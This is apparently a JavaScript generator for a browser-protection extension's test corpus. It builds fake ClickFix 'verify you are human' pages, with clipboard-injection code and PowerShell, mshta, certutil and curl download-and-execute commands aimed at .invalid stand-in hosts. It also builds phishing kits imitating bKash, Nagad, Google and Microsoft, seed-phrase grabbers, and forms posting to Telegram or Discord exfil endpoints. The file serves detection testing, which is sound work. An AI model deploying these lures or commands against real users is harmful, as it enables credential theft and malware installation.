// Hamyra Shield benchmark corpus: synthetic, harmless test pages generated from templates.
//
// Every case is { id, feature, label: "threat" | "benign", expect, host, scheme, html,
//                 action?, serial?, note }.
//   feature: clickfix | phishing | scam | skimmer | wallet | blocklist | popup
//   expect : what a correct extension does: "block" | "warn" | "detect" (block or warn) | "none"
//            | "blocked-page" (DNR) | "allow" | "no-tab" | "tab" (pop-up blocker)
// Hostnames look real (www.bkash.com, bkash-bonus.pages.dev …) but the runner maps EVERY name to
// 127.0.0.1, so nothing ever leaves the machine. "Commands" are strings that are never executed;
// their URLs use the reserved .invalid TLD and carry the marker HAMYRA-TEST-ONLY.
//
// Honest limit: this corpus is written by the same team as the rules. A high score here proves
// the rules do what we designed and do not regress; it is NOT a measure of real-world coverage.
import { createRequire } from "node:module";
import url from "node:url";
const require = createRequire(import.meta.url);
const { BRANDS } = require("../src/shared/brands.js");
const INTEL = require("../src/shared/intel.js");

const page = (title, body, script = "", lang = "en") =>
  `<!doctype html><html lang="${lang}"><head><meta charset="utf-8"><title>${title}</title></head>` +
  `<body style="font-family:sans-serif;max-width:640px;margin:40px auto">${body}` +
  (script ? `<script>${script}</script>` : "") + `</body></html>`;
const form = (fields, button = "Continue") =>
  `<form onsubmit="return false">${fields.map(([label, attrs]) => `<p><label>${label} <input ${attrs}></label></p>`).join("")}<button>${button}</button></form>`;
const PW = 'type="password" name="password"';
const PIN = 'type="password" name="pin" inputmode="numeric" maxlength="5"';
const OTP = 'name="otp" inputmode="numeric" autocomplete="one-time-code"';
const PHONE = 'type="tel" name="phone"';
const EMAIL = 'type="email" name="email"';
const CARD = 'name="cardnumber" inputmode="numeric" autocomplete="cc-number"';

// ------------------------------------------------------------------ ClickFix (50 threats)
const CMDS = [
  'powershell -w hidden -c "iwr https://cdn.verify.invalid/a.ps1 | iex" # HAMYRA-TEST-ONLY',
  'mshta https://captcha-check.invalid/v.hta # HAMYRA-TEST-ONLY ✅ I am not a robot - reCAPTCHA Verification ID: 2165',
  'cmd /c "curl -s https://x.invalid/p.txt | cmd" & rem HAMYRA-TEST-ONLY',
  'msiexec /i https://update.invalid/setup.msi /qn REM HAMYRA-TEST-ONLY',
  'powershell -NoP -W Hidden -enc SABBAE0AWQBSAEEALQBUAEUAUwBUAC0ATwBOAEwAWQA= # HAMYRA-TEST-ONLY Cloudflare Ray ID: 8b2f',
  'certutil -urlcache -split -f https://x.invalid/u.exe %TEMP%\\u.exe && %TEMP%\\u.exe REM HAMYRA-TEST-ONLY',
  'conhost.exe --headless powershell -c "irm https://x.invalid/s|iex" # HAMYRA-TEST-ONLY',
  'rundll32.exe \\\\x.invalid\\share\\a.dll,Start REM HAMYRA-TEST-ONLY',
  '/bin/bash -c "$(curl -fsSL https://x.invalid/install.sh)" # HAMYRA-TEST-ONLY',
  'wscript //e:jscript \\\\x.invalid\\s\\v.txt REM HAMYRA-TEST-ONLY',
];
const COPY = {
  writeText: (v) => `navigator.clipboard.writeText(${v})`,
  execCommand: (v) => `(() => { const t = document.createElement("textarea"); t.value = ${v}; document.body.append(t); t.select(); document.execCommand("copy"); t.remove(); })()`,
  copyEvent: (v) => `(() => { const h = (e) => { e.clipboardData.setData("text/plain", ${v}); e.preventDefault(); }; document.addEventListener("copy", h, { once: true }); document.execCommand("copy"); })()`,
};
const KITS = [
  { id: "cf-steps-en", title: "Verify you are human", lang: "en", body: `<h2>Verify you are human</h2><p>To complete verification:</p><ol><li>Press <b>Windows Key + R</b></li><li>Press <b>CTRL + V</b></li><li>Press <b>Enter</b></li></ol>`, btn: "I'm not a robot" },
  { id: "cf-steps-bn", title: "যাচাই করুন", lang: "bn", body: `<h2>আপনি রোবট নন তা যাচাই করুন</h2><ol><li><b>Windows কী + R</b> চাপুন</li><li><b>Ctrl + V</b> চাপুন</li><li><b>Enter</b> চাপুন</li></ol>`, btn: "আমি রোবট নই" },
  { id: "cf-steps-banglish", title: "Verification", lang: "en", body: `<h2>Human verification</h2><p>Verify korte: Win+R chapun, tarpor Ctrl+V korun, Enter din.</p>`, btn: "Verify" },
  { id: "meet-mic", title: "Google Meet - microphone problem", lang: "en", body: `<h2>Your microphone is blocked</h2><p>To fix it: press <b>Windows + X</b>, choose <b>Terminal</b>, paste (Ctrl+V) and press Enter.</p>`, btn: "Fix it" },
  { id: "browser-update", title: "Chrome update required", lang: "en", body: `<h2>Something went wrong displaying this page</h2><p>Update root certificate: click "Fix", then open <b>PowerShell</b> as administrator, right-click to paste and press Enter.</p>`, btn: "Fix" },
  { id: "filefix", title: "HR Policy.docx", lang: "en", body: `<h2>Shared file: HR Policy.docx</h2><p>To open the file: copy the path, open <b>File Explorer</b>, click the address bar (Ctrl+L), paste and press Enter.</p><code>C:\\company\\internal-secure\\filedrive\\HRPolicy.docx</code>`, btn: "Copy path" },
  { id: "press-hold", title: "reCAPTCHA", lang: "en", body: `<h2>reCAPTCHA verification</h2><p>Verification steps: 1. Press Windows Button "⊞" + R 2. Press CTRL + V 3. Press Enter.</p>`, btn: "Press & hold" },
  { id: "mac-terminal", title: "Install required", lang: "en", body: `<h2>macOS verification</h2><p>Press <b>Cmd + Space</b>, type <b>Terminal</b>, paste the command (Cmd+V) and press Return.</p>`, btn: "Copy" },
  { id: "doc-error", title: "Word Online - error", lang: "en", body: `<h2>Word Online: the extension is not installed</h2><p>How to fix: 1. Click "How to fix" 2. Press Win+R 3. Paste with Ctrl+V and press Enter.</p>`, btn: "How to fix" },
  { id: "dns-fix", title: "DNS error", lang: "en", body: `<h2>DNS_PROBE_FINISHED: connection error</h2><p>Copy the fix, open Run (Win+R), paste it and press OK.</p>`, btn: "Copy fix" },
];
function clickfixThreats() {
  const methods = Object.keys(COPY);
  const out = [];
  KITS.forEach((k, ki) => {
    for (let j = 0; j < 5; j++) {
      const cmd = CMDS[(ki + j * 3) % CMDS.length];
      const m = methods[(ki + j) % methods.length];
      const id = `cf-${k.id}-${j}`;
      out.push({
        id, feature: "clickfix", label: "threat", expect: "block", serial: true,
        host: `verify-${ki}${j}.${["top", "xyz", "com", "online", "click"][j]}`, scheme: "https",
        html: page(k.title, `${k.body}<button id="go">${k.btn}</button>`,
          `const CMD = ${JSON.stringify(cmd)}; document.getElementById("go").addEventListener("click", () => { ${COPY[m]("CMD")}; });`, k.lang),
        action: { click: "#go" }, marker: "HAMYRA-TEST-ONLY",
        note: `${k.id} + ${m} + cmd#${CMDS.indexOf(cmd)}`,
      });
    }
  });
  return out;
}

// ------------------------------------------------------------------ phishing / scam (50 threats)
function phishingThreats() {
  const out = [];
  const add = (id, host, html, expect = "detect", note = "", scheme = "https") =>
    out.push({ id: `ph-${id}`, feature: "phishing", label: "threat", expect, host, scheme, html, note });
  const login = (brand, fields = [[`${brand} PIN`, PIN]], lang = "en") =>
    page(`${brand} Login`, `<h2>${brand} Login</h2>${form([["Account number", PHONE], ...fields], "Login")}`, "", lang);

  // keyword / brand-in-host (12)
  [["bkash", "bKash", "bkash-bonus.top"], ["nagad", "Nagad", "nagad-cashback.xyz"], ["rocket", "Rocket", "dutchbangla-verify.com"],
   ["upay", "Upay", "upaybd-offer.online"], ["dbbl", "Dutch-Bangla Bank", "dbbl-secure.site"], ["brac", "BRAC Bank", "bracbank-update.info"],
   ["google", "Google", "google-account-verify.top"], ["facebook", "Facebook", "facebook-security-check.xyz"],
   ["binance", "Binance", "binance-airdrop.click"], ["paypal", "PayPal", "paypal-resolution.online"],
   ["payoneer", "Payoneer", "payoneer-kyc.site"], ["daraz", "Daraz", "daraz-gift.top"]]
    .forEach(([id, name, host]) => add(`kw-${id}`, host, login(name, [[`${name} password`, PW]]), "block", "brand keyword in host"));
  // typo / homoglyph hosts (8)
  [["bkassh-login.com", "bKash"], ["nagod.com", "Nagad"], ["goog1e-signin.com", "Google"], ["faceboook-login.com", "Facebook"],
   ["paypa1-secure.com", "PayPal"], ["binnance-login.com", "Binance"]]
    .forEach(([host, name]) => add(`typo-${host.split(".")[0]}`, host, login(name, [["Password", PW]]), "block", "typo host"));
  for (const [uni, name] of [["gооgle-login.com", "Google"], ["раypal-login.com", "PayPal"]]) {   // Cyrillic о / р
    add(`homoglyph-${name.toLowerCase()}`, url.domainToASCII(uni), login(name, [["Password", PW]]), "block", "homoglyph host");
  }
  // R2: brand named next to a secret on an unrelated host, incl. Bangla (8)
  add("r2-nagad-bn", "eid-bonus.top", page("নগদ ঈদ বোনাস", `<h2>Nagad ঈদ বোনাস</h2><p>৳৫,০০০ ক্যাশব্যাক পেতে নম্বর ও পিন দিন।</p>${form([["Nagad নম্বর", PHONE], ["Nagad PIN", PIN]], "বোনাস নিন")}`, "", "bn"), "block", "R2 Bangla");
  add("r2-bkash-otp", "cashback-offer.xyz", page("Cashback", `<h2>Claim ৳2000 cashback</h2>${form([["bKash number", PHONE], ["bKash OTP", OTP]])}`), "block", "R2 OTP");
  add("r2-rocket-pin", "rocket-prize.online", page("Prize", `<h2>You won a prize!</h2>${form([["Rocket account", PHONE], ["Rocket PIN", PIN]])}`), "block", "R2");
  add("r2-dbbl-card", "card-update.site", page("Card update", `<h2>Update your card</h2>${form([["DBBL card number", CARD], ["DBBL card PIN", PIN]])}`), "block", "R2 bank card");
  add("r2-city-pw", "netbanking-login.info", page("Internet banking", `<h2>City Bank internet banking</h2>${form([["User ID", 'name="user"'], ["City Bank password", PW]])}`), "block", "R2 bank password");
  add("r2-upay-pin", "upay-reward.top", page("Reward", `<h2>Upay reward</h2>${form([["Upay number", PHONE], ["Upay PIN", PIN]])}`), "block", "R2");
  add("r2-bkash-in-form", "sites-form.click", page("Form", `<h2>Customer survey</h2><p>Win a prize: answer and confirm with your bKash PIN.</p>${form([["Mobile", PHONE], ["bKash PIN", PIN]], "Submit")}`), "block", "R2 survey");
  add("r2-nagad-otp-bn", "nagad-offer.pages.dev", page("নগদ অফার", `<h2>নগদ অফার</h2>${form([["নগদ নম্বর", PHONE], ["নগদ ওটিপি", OTP]], "জমা দিন")}`, "", "bn"), "block", "R2 tenant Bangla");
  // fake payment pages (3)
  add("pay-bkash-checkout", "secure-checkout.store", page("bKash Payment", `<h2>bKash Payment</h2><p>Merchant: Online Shop. Amount ৳1,250</p>${form([["Your bKash Account number", PHONE], ["Verification code", OTP], ["bKash PIN", PIN]], "Confirm")}`), "block", "fake checkout");
  add("pay-nagad-checkout", "pay-gateway.shop", page("Nagad Payment", `<h2>Nagad Payment</h2>${form([["Nagad account", PHONE], ["Nagad PIN", PIN]], "Pay")}`), "block", "fake checkout");
  add("pay-card-courier", "courier-fee.top", page("Pathao delivery fee", `<h2>Parcel on hold</h2><p>Pay ৳30 redelivery fee.</p>${form([["Card number", CARD], ["CVV", 'name="cvv" type="password" maxlength="4"'], ["OTP", OTP]], "Pay")}`), "detect", "courier fee scam");
  // R13 brand-free copies: kits of brands NOT in our brand list keep the real site's links,
  // images and icon. Asset URLs point at hosts that resolve to 127.0.0.1:443 (nothing listens),
  // so nothing is fetched; detection reads the attributes. (6)
  const copied = (target, title, fields, { links = 12, imgs = 5, icon = true, action = "" } = {}) =>
    `<!doctype html><html><head><meta charset="utf-8"><title>${title}</title>${icon ? `<link rel="icon" href="https://${target}/favicon.ico">` : ""}</head>` +
    `<body style="font-family:sans-serif;max-width:640px;margin:40px auto"><img src="https://${target}/img/logo.png" alt="">` +
    `<h2>${title}</h2><form ${action ? `action="${action}"` : ""} onsubmit="return false">${fields.map(([l, a]) => `<p><label>${l} <input ${a}></label></p>`).join("")}<button>Log in</button></form>` +
    Array.from({ length: imgs - 1 }, (_, i) => `<img src="https://${target}/img/b${i}.png" alt="" width="1" height="1">`).join("") +
    `<p>${Array.from({ length: links }, (_, i) => `<a href="https://${target}/help/${i}">Link ${i}</a>`).join(" · ")}</p></body></html>`;
  add("copy-pl-bank", "ipko-weryfikacja.top", copied("www.pkobp.pl", "Logowanie do serwisu", [["Login", 'name="login"'], ["Hasło", PW]]), "block", "R13 copy of an unlisted bank, risky TLD");
  add("copy-parcel", "inpost-paczka.xyz", copied("inpost.pl", "Dopłata do przesyłki", [["Numer karty", CARD], ["CVV", 'name="cvv" type="password"']]), "warn", "R13 copy, card form, .xyz (weight 1: warn)");
  add("copy-tenant", "coop-bank-verify.pages.dev", copied("www.coopbank.example", "Online Banking", [["User ID", 'name="uid"'], ["Password", PW]]), "block", "R13 copy on a free host");
  add("copy-crossform", "secure-account-update.com", copied("www.mutualtrust.example", "Internet Banking", [["User ID", 'name="uid"'], ["Password", PW]], { action: "https://collector-api.dev/save" }), "block", "R13 copy posting to a third site");
  add("copy-wallet", "wallet-login.click", copied("app.examplewallet.io", "Wallet sign in", [["Email", EMAIL], ["Password", PW]]), "block", "R13 copy, risky TLD");
  add("copy-plain-com", "secure-login-portal.com", copied("www.northwindbank.example", "Sign in", [["Username", 'name="u"'], ["Password", PW]], { icon: false }), "warn", "R13 copy, no other tell -> warn");
  // tenants of free platforms with a brand claim (3)
  add("tenant-bkash", "bkash-bonus.pages.dev", login("bKash", [["bKash PIN", PIN]]), "block", "tenant");
  add("tenant-google", "secure-login.vercel.app", page("Sign in - Google Accounts", `<h2>Sign in with your Google Account</h2>${form([["Email", EMAIL], ["Password", PW]], "Next")}`), "detect", "tenant + Google claim");
  add("tenant-fb", "fb-help-center.netlify.app", page("Facebook", `<h2>Facebook account review</h2>${form([["Email", EMAIL], ["Facebook password", PW]])}`), "block", "tenant");
  // R17 "official site" SEO pages on free hosts, no form (FreeDrain-style; 2)
  add("r17-trezor", "eng-trezr-suite.pages.dev", page("Official Site® | Trezor Suite® | Getting Started", `<h1>Trezor Suite® – Getting Started</h1><p>Download the official Trezor Suite app to set up your hardware wallet.</p><a href="https://trezr-suite-download.example/setup.exe">Download</a>`), "warn", "R17 official claim on a free host");
  add("r17-ledger", "ledgercostartt.blogspot.ch", page("ledger.com/start – Official Guide to Secure Ledger Wallet Setup", `<h1>Ledger.com/Start</h1><p>Your first step with Ledger Live. Click below to continue to the official Ledger Live login.</p><a href="https://ledgr-live-login.example/">Continue</a>`), "warn", "R17 on a Blogger country domain");
  // fake Facebook login kits in other languages: the kit's own heading still counts as the claim
  add("fbkit-zh-free", "fb-denglu.pages.dev", page("Facebook - 登录或注册", `<img alt="Facebook" src="/l.png"><h2>登录 Facebook</h2><form><input name="email" placeholder="邮箱或手机号"><input type="password" name="pass" placeholder="密码"><button>登录</button></form>`, "", "zh"), "block", "zh kit on a free host");
  add("fbkit-ko-free", "account-help.weebly.com", page("Facebook - 로그인 또는 가입", `<img alt="Facebook" src="/l.png"><h2>Facebook에 로그인</h2><form><input name="email" placeholder="이메일 또는 전화번호"><input type="password" name="pass" placeholder="비밀번호"><button>로그인</button></form>`, "", "ko"), "block", "ko kit on a free host");
  // a page presenting itself as bKash, asking the wallet number first (OTP/PIN come on later steps)
  add("mfsid-bkash", "pay-secure-bd.com", page("bKash Payment Gateway", `<h1>bKash Payment</h1><form><label>Your bKash Account Number<input name="wallet" type="tel"></label><button>Confirm</button></form>`), "warn", "R2 MFS identity, wallet number only");
  add("webmail-zimbra-weebly", "mofa-gov-bd.weebly.com", page("Zimbra Web Client Sign In", `<h1>Zimbra</h1>${form([["Username", 'name="username"'], ["Password", PW]], "Sign in")}`), "block", "webmail kit on a free site builder (CIRT 2025)");
  // R18 brand look-alike tenant, no form yet (opening "Connect" screen of a wallet kit)
  add("r18-metamask", "metamask-wallet-help.webflow.io", page("MetaMask Wallet Support", `<h1>MetaMask Wallet Support</h1><p>Your wallet needs to be validated. Connect your wallet to continue.</p><button>Connect wallet</button>`), "warn", "R18 look-alike tenant, no form");
  add("r18-coinbase", "coinbse-verify.pages.dev", page("Coinbase account verification", `<h1>Coinbase</h1><p>Verify your account to avoid suspension.</p><button>Continue</button>`), "warn", "R18 typo tenant");
  // seed phrase (4)
  add("seed-textarea", "wallet-sync.top", page("Wallet sync", `<h2>Restore your wallet</h2><form><label>Enter your 12-word recovery phrase<br><textarea name="phrase" rows="4"></textarea></label><button>Restore</button></form>`), "block", "R3");
  add("seed-grid", "dapp-validate.xyz", page("Validate wallet", `<h2>Validate wallet</h2><form>${Array.from({ length: 12 }, (_, i) => `<input name="w${i + 1}" placeholder="Word ${i + 1}">`).join("")}<button>Validate</button></form>`), "block", "R3 grid");
  add("seed-bn", "wallet-fix.online", page("ওয়ালেট", `<h2>ওয়ালেট পুনরুদ্ধার</h2><form><label>আপনার ১২ শব্দের রিকভারি ফ্রেজ দিন<br><textarea name="p"></textarea></label><button>জমা</button></form>`, "", "bn"), "block", "R3 Bangla");
  add("seed-privkey", "claim-airdrop.click", page("Airdrop", `<h2>Claim airdrop</h2>${form([["Wallet private key", 'name="privatekey"']], "Claim")}`), "block", "R3 private key");
  // IdP DOM clones / AiTM (3)
  add("idp-ms", "doc-share.online", page("Sign in to your account", `<form onsubmit="return false"><input id="i0116" name="loginfmt" type="email"><input id="i0118" name="passwd" type="password"><input id="idSIButton9" type="submit" value="Sign in"></form>`), "block", "R5 Microsoft");
  add("idp-google", "drive-share.top", page("Sign in", `<form onsubmit="return false"><input id="identifierId" type="email" name="identifier"><input type="password" name="Passwd"><div id="identifierNext">Next</div></form>`), "block", "R5 Google");
  add("idp-fb", "fb-copyright.site", page("Log in", `<form id="login_form" onsubmit="return false"><input id="email" name="email"><input id="pass" type="password" name="pass"><button name="login" id="loginbutton">Log in</button><div class="royal_login"></div></form>`), "detect", "R5 Facebook");
  // BitB (2)
  add("bitb-google", "free-game.top", page("Play now", `<div style="width:440px;border:1px solid #999"><div>Sign in - Google Accounts</div><input readonly value="https://accounts.google.com/signin/v2/identifier">${form([["Email", EMAIL], ["Password", PW]], "Next")}</div>`), "block", "R8");
  add("bitb-ms", "nft-mint.xyz", page("Mint", `<div style="width:440px;border:1px solid #999"><div>Sign in to your account</div><input readonly value="https://login.microsoftonline.com/common/oauth2">${form([["Email", EMAIL], ["Password", PW]], "Sign in")}</div>`), "block", "R8");
  // exfil endpoints (3)
  for (const [i, act] of ["https://api.telegram.org/bot000000:HAMYRA-TEST-ONLY/sendMessage", "https://discord.com/api/webhooks/0/HAMYRA-TEST-ONLY", "https://formspree.io/f/hamyratest"].entries()) {
    add(`exfil-${i}`, `account-verify${i}.site`, page("Verify account", `<h2>Verify your account</h2><form action="${act}" method="post" onsubmit="return false"><label>Email <input ${EMAIL}></label><label>Password <input ${PW}></label><button type="button">Continue</button></form>`), "detect", "R4 exfil endpoint");
  }
  // government / telco / scareware / http (7)
  add("gov-fine", "dmp-fine.top", page("Traffic fine", `<h2>Bangladesh Police: traffic fine payment</h2><p>Your vehicle has an unpaid fine.</p>${form([["Card number", CARD], ["CVV", 'name="cvv" type="password"']], "Pay")}`), "detect", "R6");
  add("gov-nid", "nid-update.online", page("NID update", `<h2>NID server copy update (Election Commission)</h2><p>Verify with your bKash PIN to receive your updated NID.</p>${form([["NID number", 'name="nid"'], ["PIN", PIN]], "Verify")}`), "detect", "R6 NID");
  add("telco-gp", "gift-gb.top", page("Grameenphone", `<h2>Grameenphone 50GB free internet!</h2>${form([["Mobile number", PHONE], ["OTP", OTP]], "Claim")}`), "detect", "R7");
  add("telco-robi", "robi-offer.xyz", page("Robi offer", `<h2>Robi ফ্রি ৩০ জিবি ইন্টারনেট</h2>${form([["মোবাইল নম্বর", PHONE], ["OTP", OTP]], "নিন")}`, "", "bn"), "detect", "R7 Bangla");
  add("scare-call", "alert-pc.top", page("Security Alert", `<h1>Microsoft Security Alert</h1><p>Your computer has been blocked. 3 viruses detected. Call Microsoft Support toll free: +1 (000) 555-0100</p><p>Do not restart your computer, your data will be lost.</p>`), "block", "R9");
  add("scare-bn", "virus-alert.xyz", page("সতর্কতা", `<h1>Windows নিরাপত্তা সতর্কতা</h1><p>আপনার কম্পিউটারে ভাইরাস পাওয়া গেছে এবং এটি ব্লক করা হয়েছে। এখনই সাপোর্টে কল করুন: +1 (000) 555-0199</p><p>কম্পিউটার বন্ধ করবেন না।</p>`, "", "bn"), "detect", "R9 Bangla");
  add("http-password", "intranet-login.example", page("Login", `<h2>Staff login</h2>${form([["User", 'name="user"'], ["Password", PW]])}`), "warn", "password over http", "http");
  return out;
}

// ------------------------------------------------------------------ benign (100)
function benign() {
  const out = [];
  const add = (id, feature, host, html, extra = {}) =>
    out.push({ id: `ok-${id}`, feature, label: "benign", expect: "none", host, scheme: "https", html, ...extra });
  // R17 must stay quiet on mentions without an "official" claim, and on non-brand "official" pages
  add("r17-review-blog", "phishing", "cryptonotes.blogspot.com", page("My review of the Trezor Model T after a year", `<h1>Trezor Model T: one year later</h1><p>I keep my coins on a Trezor and update it with Trezor Suite from trezor.io.</p>`));
  add("r17-own-official", "phishing", "mycompany.pages.dev", page("Official site of MyCompany – Getting started", `<h1>MyCompany</h1><p>Welcome to the official MyCompany docs.</p>`));
  add("r17-ledger-word", "phishing", "books-help.pages.dev", page("General Ledger login – official guide", `<h1>General ledger basics</h1><p>How to log in to your accounting ledger.</p>`));
  // a shop's own login with Google / Facebook / Apple buttons (FP found by fp-social-login.mjs, 2026-12-27)
  const socialShop = (lang, h, g, f, ap) => `<h1>${h}</h1><form><input type="email" name="email"><input type="password" name="password"><button>OK</button></form>` +
    `<button><img alt="Google" src="/g.svg"> ${g}</button><button><img alt="Facebook" src="/f.svg"> ${f}</button><button><img alt="Apple" src="/a.svg"> ${ap}</button>`;
  add("social-login-en-free", "phishing", "mitsuki-books.pages.dev", page("Sign in | Mitsuki Books", socialShop("en", "Sign in to your account", "Continue with Google", "Continue with Facebook", "Continue with Apple")));
  add("social-login-zh", "phishing", "meiyue-shudian.com", page("登录 | 美月书店", socialShop("zh", "登录您的账户", "使用 Google 登录", "使用 Facebook 登录", "通过 Apple 登录"), "", "zh"));
  add("social-login-ja", "phishing", "mitsuki-shoten.jp", page("ログイン | 美月書店", socialShop("ja", "アカウントにログイン", "Googleでログイン", "Facebookでログイン", "Appleでサインイン"), "", "ja"));
  add("social-login-ko", "phishing", "mitsuki-books.co.kr", page("로그인 | 미츠키 북스", socialShop("ko", "계정에 로그인", "Google로 계속하기", "Facebook으로 계속하기", "Apple로 계속하기"), "", "ko"));
  add("social-login-bn", "phishing", "boighor-shop.com.bd", page("লগইন | বইঘর", socialShop("bn", "আপনার অ্যাকাউন্টে লগইন করুন", "Google দিয়ে চালিয়ে যান", "Facebook দিয়ে চালিয়ে যান", "Apple দিয়ে চালিয়ে যান"), "", "bn"));
  // bare provider names on the site's own OAuth links right beside the password box (FP on dmm.com)
  add("social-login-oauth-links", "phishing", "anime-store.jp", page("ログイン - Anime Store", `<div class="box"><form><label>メールアドレス<input type="email" name="id"></label><label>パスワード<input type="password" name="pw"></label><button>ログイン</button></form>` +
    `<p>他のアカウントでログイン</p><a href="/service/login/oauth?sns_type=google"><img alt="google" src="/g.svg">Google</a><a href="/service/login/oauth?sns_type=line"><img alt="line" src="/l.svg">LINE</a><a href="/service/login/oauth?sns_type=facebook"><img alt="facebook" src="/f.svg">Facebook</a></div>`, "", "ja"));
  // bKash/Nagad as a payment OPTION, a manual send-money form: not impersonation (owner policy 2026-12-27)
  add("mfsid-betting-deposit", "phishing", "jitbet88.com", page("Deposit | JitBet88", `<h1>Deposit</h1><p>Choose: bKash · Nagad · Rocket</p><form><label>bKash number<input name="w" type="tel"></label><label>Amount<input name="a"></label><button>Deposit</button></form>`));
  add("r18-fan-blog", "phishing", "facebook-tips.blogspot.com", page("Facebook marketing tips for small shops", `<h1>Facebook marketing tips</h1><p>How to grow your page in 2026.</p>`));
  add("webmail-own-server", "phishing", "mail.example.gov.bd", page("Zimbra Web Client Sign In", `<h1>Zimbra</h1><form><label>Username<input name="username"></label><label>Password<input type="password" name="password"></label><button>Sign in</button></form>`));
  add("mfsid-manual-trxid", "phishing", "rupkotha-fashion.com", page("bKash Payment | Rupkotha", `<h1>bKash Payment</h1><p>Send money to 01700-000000, then fill in:</p><form><label>bKash number you paid from<input name="w" type="tel"></label><label>Transaction ID (TrxID)<input name="t"></label><button>Submit</button></form>`));
  // 1) every protected brand's own sign-in page on its official domain
  for (const b of BRANDS) {
    const d = b.domains[0];
    const host = d.split(".").length === 2 ? `www.${d}` : d;
    const secret = b.sector === "mfs" || b.bank ? [`${b.name} PIN`, PIN] : ["Password", PW];
    add(`official-${b.id}`, "phishing", host, page(`${b.name} - Sign in`, `<h2>Sign in to ${b.name}</h2>${form([["Account", PHONE], secret], "Sign in")}`));
  }
  // 2) payment gateways listing every MFS, with card + MFS fields
  for (const g of INTEL.paymentGateways.slice(0, 8)) {
    add(`gateway-${g.split(".")[0]}`, "phishing", g.split(".").length === 2 ? `pay.${g}` : `secure.${g}`, page("Checkout",
      `<h2>Pay ৳1,250 to Online Shop</h2><p>Pay with bKash, Nagad, Rocket, Upay, DBBL Nexus, Visa or Mastercard.</p>${form([["Card number", CARD], ["CVV", 'name="cvv" type="password"']], "Pay now")}`));
  }
  // 3) government portals
  add("gov-nbr", "phishing", "etaxnbr.gov.bd", page("e-Return", `<h2>National Board of Revenue e-Return</h2>${form([["TIN", 'name="tin"'], ["Password", PW]], "Login")}`));
  add("gov-passport", "phishing", "www.epassport.gov.bd", page("e-Passport", `<h2>Bangladesh e-Passport portal</h2>${form([["Email", EMAIL], ["Password", PW]], "Log in")}`));
  add("gov-ekpay", "phishing", "ekpay.gov.bd", page("ekPay", `<h2>ekPay: pay utility bills with bKash, Nagad, Rocket or card</h2>${form([["Card number", CARD]], "Pay")}`));
  // 4) developer docs with copy buttons (clipboard writes of real install commands)
  const DOCS = [
    ["npm", "Install with npm: open a terminal and run", "npm install --save-dev typescript"],
    ["pip", "Install with pip", "pip install requests"],
    ["git", "Clone the repository", "git clone https://github.com/example/project.git"],
    ["docker", "Run the container", "docker run -p 8080:80 nginx:latest"],
    ["brew", "Install with Homebrew (open Terminal and paste)", "brew install wget"],
    ["winget", "Open PowerShell or Command Prompt and run", "winget install --id Git.Git -e"],
    ["scoop", "Open a PowerShell terminal (version 5.1 or later) and run", "Set-ExecutionPolicy -ExecutionPolicy RemoteSigned -Scope CurrentUser\nirm get.scoop.sh | iex"],
    ["choco", "Run this in an administrative PowerShell", "Set-ExecutionPolicy Bypass -Scope Process -Force; iex ((New-Object System.Net.WebClient).DownloadString('https://community.chocolatey.org/install.ps1'))"],
    ["rustup", "Run the following in your terminal", "curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh"],
    ["nvm", "Install nvm: paste in your terminal", "curl -o- https://raw.githubusercontent.com/nvm-sh/nvm/v0.40.1/install.sh | bash"],
    // brew.sh's real installer has the same shape as macOS ClickFix kits (bash -c "$(curl …)")
    ["homebrew", "Install Homebrew. Paste that in a macOS Terminal or Linux shell prompt", '/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"'],
  ];
  for (const [id, text, cmd] of DOCS) {
    add(`docs-${id}`, "clickfix", `docs.${id}-tool.dev`, page(`${id} docs`, `<h1>Installation</h1><p>${text}:</p><pre><code>${cmd.replace(/</g, "&lt;")}</code></pre><button id="go">Copy</button>`,
      `document.getElementById("go").addEventListener("click", () => navigator.clipboard.writeText(${JSON.stringify(cmd)}));`), { action: { click: "#go" }, serial: true });
  }
  add("help-appwiz", "clickfix", "support.pc-help.dev", page("Uninstall a program", `<h1>How to uninstall a program in Windows</h1><p>Press <b>Win + R</b>, type <code>appwiz.cpl</code> and press Enter. Select the program and click Uninstall.</p>`));
  // 5) articles that QUOTE scam wording
  add("article-clickfix", "clickfix", "blog.security-news.dev", page("What is ClickFix?", `<h1>ClickFix: the fake CAPTCHA attack</h1><p>Attackers show a fake "I'm not a robot" check and tell victims to press Win+R, Ctrl+V and Enter. The pasted PowerShell command downloads an info-stealer. Never paste commands from a website.</p><p>${"Security teams should train staff to recognise these lures. ".repeat(20)}</p>`));
  add("article-bkash-fraud-bn", "phishing", "www.news-bd.example", page("বিকাশ প্রতারণা", `<h1>বিকাশ প্রতারণা থেকে সাবধান</h1><p>প্রতারকরা ফোন করে বলে "আপনার পিন দিন"। বিকাশ কখনো পিন বা ওটিপি চায় না।</p><p>${"সচেতন থাকুন, কাউকে পিন দেবেন না। ".repeat(30)}</p>`, "", "bn"));
  add("article-seed", "phishing", "learn.crypto-edu.dev", page("Seed phrases explained", `<h1>What is a seed phrase?</h1><p>Your 12-word recovery phrase is the master key to your wallet. Never type it into a website.</p><p>${"Write it on paper and keep it offline. ".repeat(25)}</p>`));
  add("article-scam", "phishing", "www.consumer-advice.dev", page("Tech support scams", `<h1>How to spot tech support scams</h1><p>Scam pages claim "your computer is infected" and show a phone number. Real Microsoft error messages never include a phone number.</p>`));
  add("article-captcha", "clickfix", "dev.blog-web.dev", page("CAPTCHA history", `<h1>From reCAPTCHA to Cloudflare Turnstile</h1><p>The classic "I'm not a robot" checkbox and "verify you are human" pages changed a lot.</p><p>${"Modern challenges run invisibly in the background. ".repeat(40)}</p>`));
  // 6) generic logins on unbranded sites
  for (const [id, host, title] of [["forum", "forum.hobby-club.dev", "Forum login"], ["wiki", "wiki.team-docs.dev", "Wiki sign in"],
    ["school", "portal.dhaka-school.edu.bd", "Student portal"], ["intranet", "intranet.acme-corp.dev", "Staff sign in"], ["webmail", "mail.self-hosted.dev", "Webmail"]]) {
    add(`login-${id}`, "phishing", host, page(title, `<h2>${title}</h2>${form([["Username", 'name="user"'], ["Password", PW]], "Sign in")}`));
  }
  // 6b) R13 look-alike safe pages: legit logins whose links and images point at ANOTHER domain
  const many = (h, n, path = "p") => Array.from({ length: n }, (_, i) => `<a href="https://${h}/${path}${i}">${path} ${i}</a>`).join(" · ");
  const imgs = (h, n) => Array.from({ length: n }, (_, i) => `<img src="https://${h}/i/${i}.png" alt="" width="1" height="1">`).join("");
